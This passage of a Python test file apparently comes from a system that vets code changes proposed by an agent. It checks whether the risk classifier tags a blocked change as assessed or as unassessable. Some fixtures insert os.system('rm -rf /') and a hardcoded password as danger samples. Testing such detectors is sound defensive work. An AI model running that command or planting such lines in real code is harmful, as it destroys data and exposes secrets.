        ) == ImpactVerdict.UNASSESSABLE

    def test_empty_diff_is_tagged_unassessable(self):
        assert self._tag(diff="", base_content="x = 0\n") == ImpactVerdict.UNASSESSABLE

    def test_a_risk_red_is_tagged_assessed(self):
        """The classifier looked and did not like it — that IS an assessment."""
        assert self._tag(
            diff="--- a\n+++ b\n@@ -1 +1 @@\n-x = 0\n+os.system('rm -rf /')\n",
            base_content="x = 0\n",
        ) == ImpactVerdict.ASSESSED

    def test_low_confidence_red_is_tagged_assessed(self):
        """A red that comes from distrusting the DIAGNOSIS still read the diff."""
        assert self._tag(
            diff=TestClassifyImpact._MULTI_DIFF,
            base_content=TestClassifyImpact._MULTI_SOURCE,
            confidence=0.1,
        ) == ImpactVerdict.ASSESSED

    def test_yellow_and_green_are_tagged_assessed(self):
        assert self._tag(
            diff="--- a\n+++ b\n@@ -1 +1 @@\n-x = 0\n+import os\n",
            base_content="x = 0\n",
        ) == ImpactVerdict.ASSESSED
        assert self._tag(
            diff=TestClassifyImpact._MULTI_DIFF,
            base_content=TestClassifyImpact._MULTI_SOURCE,
        ) == ImpactVerdict.ASSESSED

    def test_the_tag_survives_a_reword_of_the_reason_prose(self):
        """#166, the whole point: the reason strings are PRESENTATIONAL.

        Rewording one used to silently un-flag the verdict, because the reason
        string WAS the discriminator. Nothing may branch on the prose now.
        """
        monkey = "the source could not be read (reworded copy)"
        original = impact_mod.UNASSESSABLE_NO_SOURCE
        impact_mod.UNASSESSABLE_NO_SOURCE = monkey
        try:
            zone, reasons, verdict = classify_impact(
                diff="--- a\n+++ b\n@@ -1 +1 @@\n-x = 0\n+x = 1\n",
                base_content=None,
                confidence=0.9,
            )
        finally:
            impact_mod.UNASSESSABLE_NO_SOURCE = original

        assert reasons == [monkey], "the new copy is what the operator reads"
        assert verdict == ImpactVerdict.UNASSESSABLE
        assert is_unassessable(zone, verdict) is True


class TestIsUnassessable:
    """The read surface's discriminator for the two kinds of RED.

    Both block, identically — the zone math is untouched. But an operator
    seeing red on a green-ceilinged Module needs to know whether the agent
    proposed something dangerous or simply could not read the source.
    """

    def _verdict(self, *, diff: str, base_content: str | None) -> tuple[str, str]:
        zone, _reasons, verdict = classify_impact(
            diff=diff, base_content=base_content, confidence=0.9,
        )
        return zone, verdict

    def test_true_when_source_could_not_be_read(self):
        assert is_unassessable(*self._verdict(
            diff="--- a\n+++ b\n@@ -1 +1 @@\n-x = 0\n+x = 1\n", base_content=None,
        )) is True

    def test_true_when_diff_is_empty(self):
        assert is_unassessable(*self._verdict(diff="", base_content="x = 0\n")) is True

    def test_false_for_a_genuine_red_impact(self):
        """A danger-pattern RED is an assessment, not a failure to assess."""
        zone, verdict = self._verdict(
            diff="--- a\n+++ b\n@@ -1 +1 @@\n-x = 0\n+os.system('rm -rf /')\n",
            base_content="x = 0\n",
        )
        assert zone == Zone.RED  # it looked — it just didn't like it
        assert is_unassessable(zone, verdict) is False

    def test_false_for_a_secret_red_impact(self):
        assert is_unassessable(*self._verdict(
            diff="--- a\n+++ b\n@@ -1 +1 @@\n-x = 0\n+password = 'hunter2'\n",
            base_content="x = 0\n",
        )) is False

    def test_false_for_green_and_yellow(self):
        assert is_unassessable(*self._verdict(
            diff="--- a\n+++ b\n@@ -1 +1 @@\n-x = 0\n+x = 1\n",
            base_content="x = 0\n",
        )) is False

    def test_false_for_a_missing_or_unknown_tag(self):
        """Pre-migration-013 rows the backfill left NULL, and anything we do
        not recognise, stay the plain red they were — never softened, never
        claimed as unassessable."""
        assert is_unassessable(Zone.RED, None) is False
        assert is_unassessable(Zone.RED, "") is False
        assert is_unassessable(Zone.RED, "something-else") is False
        assert is_unassessable(None, None) is False

    def test_false_when_the_impact_is_not_red(self):
        """An incoherent row — unassessable tag, non-red impact — is reported
        as the ordinary verdict it claims, never as a block."""
        assert is_unassessable(Zone.GREEN, ImpactVerdict.UNASSESSABLE) is False
        assert is_unassessable(Zone.YELLOW, ImpactVerdict.UNASSESSABLE) is False

    def test_the_reason_prose_is_not_the_discriminator(self):
        """#166: carrying the #144 reason string proves nothing on its own —
        only the tag decides."""
        assert is_unassessable(Zone.RED, UNASSESSABLE_NO_SOURCE) is False
        assert is_unassessable(Zone.RED, UNASSESSABLE_EMPTY_DIFF) is False
